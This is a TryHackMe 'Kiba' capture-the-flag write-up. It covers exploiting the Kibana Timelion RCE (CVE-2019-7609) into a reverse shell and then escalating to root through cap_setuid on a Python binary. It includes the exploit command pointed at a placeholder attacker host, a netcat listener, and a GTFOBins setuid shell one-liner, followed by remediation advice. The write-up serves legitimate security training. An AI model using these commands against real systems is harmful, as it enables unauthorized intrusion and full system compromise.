# TryHackMe — Kiba

**Platform:** TryHackMe
**Difficulty:** Easy
**OS:** Linux (Ubuntu)
**Skills:** Kibana Timelion unauthenticated RCE (CVE-2019-7609), Linux capabilities enumeration, `cap_setuid` abuse on a non-standard Python binary

> This writeup redacts flag values, keeping the method visible without handing over the room's answer directly.

## Summary

Kiba is an easy-rated Linux room built entirely around **Kibana**, the data visualization frontend commonly paired with Elasticsearch. An outdated Kibana install (6.5.4) is vulnerable to a well-known unauthenticated remote code execution flaw in its Timelion visualizer. A public exploit automates the attack directly into a reverse shell. Root is obtained through an unusually direct privilege escalation vector: a custom-named Python 3 binary, tucked away in a hidden directory, has the `cap_setuid` Linux capability set — the same effective result as a SUID binary, trivially abused to escalate directly.

## Enumeration

### Nmap

```
22/tcp   open  ssh          OpenSSH 7.2p2 Ubuntu 4ubuntu2.8
80/tcp   open  http         Apache httpd 2.4.18 (empty/default page)
5044/tcp open  lxi-evntsvc  (Logstash Beats input, commonly paired with ELK stacks)
5601/tcp open  esmagent     (Kibana)
```

### Kibana Version Fingerprinting

Browsing to port 5601 confirmed a Kibana instance. The **Management** section's "About" / stack information revealed the exact version:

```
Kibana 6.5.4
```

## Initial Access

### CVE-2019-7609 — Kibana Timelion RCE

Kibana versions prior to 6.6.1 (and 5.6.15 for the 5.x branch) are vulnerable to **CVE-2019-7609**, a remote code execution flaw in the **Timelion** visualizer. Timelion allows evaluating chained, spreadsheet-like expressions server-side, and due to insufficient sandboxing of its expression evaluation (via a prototype pollution-adjacent flaw in the underlying JavaScript sandbox), a crafted Timelion sheet can escape its intended restrictions and execute arbitrary Node.js code — and from there, arbitrary OS commands — on the Kibana server itself.

A public exploit automates the full chain:

```bash
git clone https://github.com/LandGrey/CVE-2019-7609.git
cd CVE-2019-7609
python CVE-2019-7609-kibana-rce.py -u http://10.10.170.214:5601 -host <attacker-ip> -port 4444 --shell
```

With a listener running on the attacker machine:

```bash
rlwrap nc -nlvp 4444
```

Running the exploit returned a reverse shell. `user.txt` was retrieved from `/home/kiba/user.txt`.

## Privilege Escalation

### Discovering an Abusable Linux Capability

Rather than checking for SUID binaries alone, Linux **capabilities** were enumerated directly, since capabilities can grant SUID-equivalent powers to a binary without the SUID bit itself being set:

```bash
getcap -r / 2>/dev/null
```

```
/home/kiba/.hackmeplease/python3 = cap_setuid+ep
```

A custom-placed Python 3 interpreter, tucked away in a hidden directory, had the **`cap_setuid`** capability set — meaning any process run through it can call `setuid()` to change its own user ID, including to `0` (root), regardless of the invoking user's actual privileges.

### Exploitation

[GTFOBins](https://gtfobins.github.io/gtfobins/python/#capabilities) documents the standard technique for abusing this capability on any Python interpreter:

```bash
/home/kiba/.hackmeplease/python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

This spawned a shell running as **root**. For a more usable, fully interactive session:

```bash
SHELL=/bin/bash script -q /dev/null
```

`root.txt` was retrieved from `/root/root.txt`, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| CVE-2019-7609 (Kibana Timelion RCE) | An outdated, unpatched Kibana version with an exploitable sandbox escape in its Timelion visualizer | Patch/upgrade Kibana to 6.6.1+ (or the corresponding fixed 5.x release); restrict network access to Kibana/Elasticsearch management interfaces to trusted hosts only |
| Excessive `cap_setuid` capability on a custom Python binary | A deliberately placed Python interpreter was granted a powerful capability, directly equivalent to a SUID root binary | Never assign `cap_setuid` (or other powerful capabilities) to general-purpose interpreters; audit capability assignments regularly with `getcap -r /`, since they're easy to overlook compared to traditional SUID bit checks |

## Tools Used

- `nmap` — port/service scanning
- Web browser — Kibana version fingerprinting
- [`CVE-2019-7609`](https://github.com/LandGrey/CVE-2019-7609) PoC — Kibana Timelion RCE exploitation
- `netcat` — reverse shell listener
- `getcap` — Linux capability enumeration
- Python (`cap_setuid` abuse, per GTFOBins) — privilege escalation to root
